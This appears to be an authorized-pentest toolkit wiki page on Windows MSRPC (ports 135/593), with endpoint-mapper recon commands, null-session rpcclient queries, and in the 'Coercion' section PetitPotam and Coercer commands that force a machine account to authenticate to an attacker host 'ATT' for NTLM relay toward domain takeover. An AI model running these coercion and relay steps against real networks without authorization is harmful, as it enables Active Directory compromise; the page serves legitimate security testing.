---
service: msrpc
title: MSRPC Endpoint Mapper
ports: 135, 593
aliases: epmap, loc-srv, msrpc
---

# MSRPC — quick wins

**When you see it:** 135/tcp open → the Windows RPC endpoint mapper. On its own it's recon,
but the endpoints it lists include the coercion interfaces (MS-EFSR, MS-RPRN, MS-DFSNM) that
force a machine account to authenticate to you — the front end of an NTLM relay to AD CS /
LDAP. This is a read-only mapper probe; coercion itself is a separate authorized step.

> Authorized testing only. Triage (rpcdump) is read-only. Coercion (marked ✏️) makes the
> target authenticate outbound to a host you name — only run it with relay infrastructure and
> written sign-off; it can be noisy and is a real auth event.

<!-- v36_25_ref_begin -->

## Dispatcher reference

Per-dispatcher operator reference, mechanically derived from the shipped registry at cut-time. Regenerate with `python3 scripts/_v36_25_wiki_reference.py`.

### Invocation

```sh
OUT=./out ENUM_USER=... ENUM_PASS=... \
  aranumtoolkit/network/enum-msrpc.sh <ip[:port]>
```

- Dispatcher script: `aranumtoolkit/network/enum-msrpc.sh` (manual-only: false; opt-in gate required: false).
- Default ports (from wiki frontmatter): `135, 593`.
- No `ENUM_*` environment gate variables in the dispatcher source — `OUT` and credential vars (`ENUM_USER`, `ENUM_PASS`, `ENUM_HASH`) are the only inputs.

### Tool chain

The dispatcher invokes the following external tool families (from `aranumtoolkit/network/dispatchers.json`):
- `impacket`
- `nmap`
- `samba`

### Phase catalog

- **1 / discovery** — Endpoint mapper reachability
- **2 / enumeration** — RPC endpoint inventory

### Risk & scope

- Tags: `windows`, `rpc`.
- Priority base: `640`.
- Next action: Review rpcdump endpoints for high-value interfaces

### Validation history

Verdicts carried forward from the cumulative sweeps shipped in `aranumtoolkit/network/dispatcher_validation.json` and the two real-network sweep JSONs under `docs/research/`:

- v18 mock-listener sweep (v0.36.18): MOCK-REACHED-CLEAN.
- v19 mock-listener sweep v2 (v0.36.19): MOCK-REACHED-CLEAN.

<!-- v36_25_ref_end -->

## Triage (read-only)
```sh
impacket-rpcdump H                          # or rpcdump.py — full endpoint/interface list
rpcdump.py H | grep -iE "efs|spool|dfs|fax"  # coercion-relevant interfaces
rpcclient -U '' -N H                         # null session (srvinfo, enumdomusers)
nmap -p 135 --script msrpc-enum H
```

## Quick wins

### Endpoint mapper dump → interface inventory
```sh
impacket-rpcdump H
```
*Why:* lists every registered RPC interface + its dynamic port — reveals which coercion and
management interfaces the host exposes (EFSRPC, spoolss, DFS, task scheduler) and where they
bind, guiding both coercion and lateral movement.

### Classify the interface → choose the next step
After the dispatcher writes `rpcdump_<port>.txt`, map each interface group to the right
follow-up before running anything else:
- **MS-EFSR / MS-RPRN / MS-DFSNM / MS-FSRVP** → authorized coercion testing (relay chain
  prepared, see below).
- **MS-SAMR / MS-LSAD** → identity + domain enumeration via `rpcclient` (`enumdomusers`,
  `querydominfo`, `lsaquery`, `lookupsids`) — null session first, then any creds you have.
- **MS-DCOM** → credentialed lateral-movement review (`impacket-wmiexec`, `impacket-dcomexec`)
  only with written authorization.
- **MS-RPRN** → correlate with SMB findings (`wiki/smb.md` signing state) before assessing
  SpoolSample / PrintNightmare (**CVE-2021-34527**, related CVE-2021-1675). Signing enforced
  + EPA on AD CS kills most relays; invest coercion effort accordingly.

### Coercion → NTLM relay front-end ✏️
```sh
# force the machine account to auth to ATT (run a relay/Responder there):
petitpotam.py -u USER -p PASS ATT H          # MS-EFSR  (CVE-2021-36942 family)
coercer coerce -u USER -p PASS -t H -l ATT   # sweeps MS-RPRN/MS-EFSR/MS-DFSNM/MS-FSRVP
```
*Why:* PetitPotam (MS-EFSR) / PrinterBug (MS-RPRN) / DFSCoerce (MS-DFSNM) make the target's
machine account authenticate to `ATT`; relayed to AD CS HTTP enrollment (ESC8) or LDAP that
yields a DC takeover. Even an unauthenticated PetitPotam works on unpatched hosts.

### Null-session recon via rpcclient
```sh
rpcclient -U '' -N H -c 'srvinfo;enumdomusers;querydominfo'
```
*Why:* where the null session is allowed, you pull OS version, domain users, and password
policy over the same RPC surface — no creds needed.

## aranum helpers
- `aranumtoolkit/network/enum-msrpc.sh` — dispatcher. Picks one `rpcdump` implementation
  (`impacket-rpcdump` if present, else `rpcdump.py`) and then runs any available `rpcclient`
  and `nmap msrpc-enum` probes **independently** — not as a four-stage fallback chain.
  Review every per-host artifact (`rpcdump_<port>.txt`, `rpcclient_<port>.txt`,
  `msrpc_nmap_<port>.txt`) because only two narrow success conditions ever emit a finding
  and the probe failures are suppressed on purpose.
- Only `nmap` actually uses the target's `--port`; `rpcdump` and `rpcclient` are called with
  the IP alone and use their default transports (endpoint mapper and SMB respectively).
  The output filenames still embed the parsed port, which can create misleading evidence
  provenance — don't assume `rpcdump_593.txt` was fetched from 593/tcp; the file is from
  135 and the suffix is label-only.
- See also `wiki/smb.md`, `wiki/ldap.md`, `wiki/kerberos.md` for the relay/AD side.

After the endpoint mapper is reachable the dispatcher writes a product fingerprint line — the interface count plus anonymous srvinfo together identify the service as Windows MSRPC, not a generic DCE/RPC listener.


## Gotchas
- The mapper (135) hands out *dynamic* high ports for each interface — the actual RPC call goes there, so firewalls that only allow 135 may still block the follow-up.
- Coercion is loud and logged (machine-account auth to an unusual host) — coordinate with the blue team / engagement owner.
- SMB signing enforced + EPA on AD CS neutralizes most relays — check `enum-smb.sh` signing status before investing in coercion.
- 593/tcp is RPC-over-HTTP (the same mapper), but note the dispatcher's provenance quirk
  above: passing `--port 593` targets `nmap` at 593 but leaves `rpcdump`/`rpcclient` on
  their defaults. Re-run those tools with explicit transport flags (`rpcdump.py H:593[/HTTP]`,
  `rpcclient -p 593 H`) when 135 is filtered.
- `rpcclient` evidence fires a finding only on the single pattern `Server Type:` — a successful
  null session whose first command fails but later commands succeed can still produce a usable
  `rpcclient_<port>.txt` with no finding. Read the file before declaring the host closed.
- `nmap msrpc-enum` results are saved but never summarized into a finding — the dispatcher
  does not parse them. Grep `msrpc_nmap_<port>.txt` by hand for `MSRPC: ERROR` vs. interface
  listings when the primary rpcdump path emitted nothing.

## Sources
- impacket `rpcdump.py`/`petitpotam.py`; Coercer (p0dalirius); PetitPotam / PrinterBug / DFSCoerce advisories; HackTricks `135-pentesting-msrpc`.

If none of `impacket-rpcdump`, `rpcdump.py`, `rpcclient` or `nmap` is installed, the dispatcher emits a tool-not-found note and skips the endpoint enumeration — install Impacket and samba-common-bin before running on 135.

<!-- rev10:capabilities:start -->
<!-- synced from enum-msrpc.sh @ aranum v0.36.26 on 13DEC2026 by scripts/wiki-sync-capabilities.py — DO NOT HAND-EDIT this block -->

## Capabilities (aranum v0.36.26)

### CLI flags

- `--output`
- `--port`
- `--targets`
- `--timeout`

### External tools used

`impacket`, `nmap`, `rpcclient`

<!-- rev10:capabilities:end -->

<!-- v8_validation:begin -->
<!-- generated by scripts/inject-v8-validation-content.py — DO NOT HAND-EDIT this block -->

## v8 real-network validation (aranum v0.36.27)

**Kind:** REAL-DAEMON — the v8 sweep brings up a real upstream daemon on an internal Docker network and runs `enum-msrpc.sh` against its real IP, exactly as it would run against a live engagement target.

**Image:** `dperson/samba`

**Wire-protocol surface:** dperson/samba serves SMB + MS-RPC over 445/tcp — msrpc dispatcher probes MS-RPC endpoints via SMB.

**Live run (13DEC2026 UTC):** verdict `LIVE-REAL-FINDING`, dispatcher rc=`0`, duration `0.72s`, container IP `172.22.0.2`.

The dispatcher produced evidence against the real daemon — the enumeration logic exercised the real wire protocol and parsed a real response, not a captured-response substitute.

<!-- v8_validation:end -->

